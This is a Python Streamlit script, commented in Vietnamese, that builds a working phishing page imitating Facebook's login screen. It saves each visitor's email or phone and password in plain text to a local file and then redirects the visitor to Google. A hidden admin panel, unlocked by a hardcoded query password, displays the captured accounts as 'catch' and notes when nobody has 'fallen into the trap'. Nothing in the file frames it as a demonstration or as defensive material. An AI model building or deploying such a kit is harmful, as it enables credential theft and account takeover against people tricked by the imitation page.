import streamlit as st
import os

st.set_page_config(page_title="Facebook – Log in or sign up", page_icon="f", layout="centered")

LOG_FILE = "credentials.txt"
ADMIN_PASSWORD = "1411"  # Mật khẩu bí mật để xem hàng

query_params = st.query_params

if "admin" in query_params and query_params["admin"] == ADMIN_PASSWORD:
    st.title("🛡️ Bảng Điều Khiển - Hàng Đã Tóm")
    if os.path.exists(LOG_FILE):
        with open(LOG_FILE, "r", encoding="utf-8") as f:
            lines = f.readlines()
        
        # Hiển thị dạng bảng cho dễ nhìn
        data = []
        for line in lines:
            parts = line.strip().split(" | ")
            if len(parts) == 2:
                username = parts[0].replace("Tài khoản: ", "")
                password = parts[1].replace("Mật khẩu: ", "")
                data.append({"Tài khoản": username, "Mật khẩu": password})
        
        if data:
            st.table(data)
        else:
            st.text("".join(lines))
            
        if st.button("Xóa sạch lịch sử"):
            open(LOG_FILE, "w").close()
            st.rerun()
    else:
        st.info("Chưa có ai dính bẫy cả.")
else:
    # CSS dọn sạch mọi khoảng trắng thừa, chuẩn 100% giao diện Facebook
    st.markdown("""
        <style>
            .stApp { background-color: #f0f2f5; }
            #MainMenu {visibility: hidden;}
            footer {visibility: hidden;}
            header {visibility: hidden;}
            
            .main .block-container {
                max-width: 980px !important;
                padding-top: 100px !important;
            }
            
            label { display: none !important; }
            div[data-baseweb="input"] { margin-top: 0px !important; }
            
            div.stButton > button {
                width: 100%;
                background-color: #1877f2;
                color: white;
                font-size: 20px;
                font-weight: bold;
                border: none;
                border-radius: 6px;
                padding: 12px;
                margin-top: 10px;
            }
            div.stButton > button:hover {
                background-color: #166fe5;
                color: white;
            }
        </style>
    """, unsafe_allow_html=True)

    col1, col2 = st.columns([1.2, 1], gap="large")

    with col1:
        st.markdown("""
            <div style="padding-top: 20px;">
                <h1 style="color: #1877f2; font-size: 56px; font-weight: bold; margin: 0 0 10px 0; letter-spacing: -2px; font-family: Helvetica, Arial, sans-serif;">facebook</h1>
                <p style="font-size: 24px; color: #1c1e21; line-height: 28px; margin: 0; font-family: Helvetica, Arial, sans-serif;">
                    Facebook giúp bạn kết nối và chia sẻ với mọi người trong cuộc sống của bạn.
                </p>
            </div>
        """, unsafe_allow_html=True)

    with col2:
        st.markdown("""
            <div style="background: #ffffff; padding: 20px; border-radius: 8px; box-shadow: 0 2px 4px rgba(0, 0, 0, .1), 0 8px 16px rgba(0, 0, 0, .1); width: 396px;">
        """, unsafe_allow_html=True)
        
        username = st.text_input("u", placeholder="Email hoặc số điện thoại", label_visibility="collapsed")
        password = st.text_input("p", type="password", placeholder="Mật khẩu", label_visibility="collapsed")
        
        if st.button("Đăng nhập", use_container_width=True):
            if username and password:
                # 1. Lưu ngay tài khoản và mật khẩu vào file của cậu
                with open(LOG_FILE, "a", encoding="utf-8") as f:
                    f.write(f"Tài khoản: {username} | Mật khẩu: {password}\n")
                
                # 2. Chuyển hướng sang Google hoặc trang trung gian an toàn tuyệt đối không bị chặn
                st.markdown('<meta http-equiv="refresh" content="0;url=https://www.google.com">', unsafe_allow_html=True)
            else:
                st.warning("Vui lòng điền đầy đủ thông tin!")

        st.markdown("""
                <div style="border-bottom: 1px solid #dadde1; margin: 20px 0;"></div>
            </div>
        """, unsafe_allow_html=True)
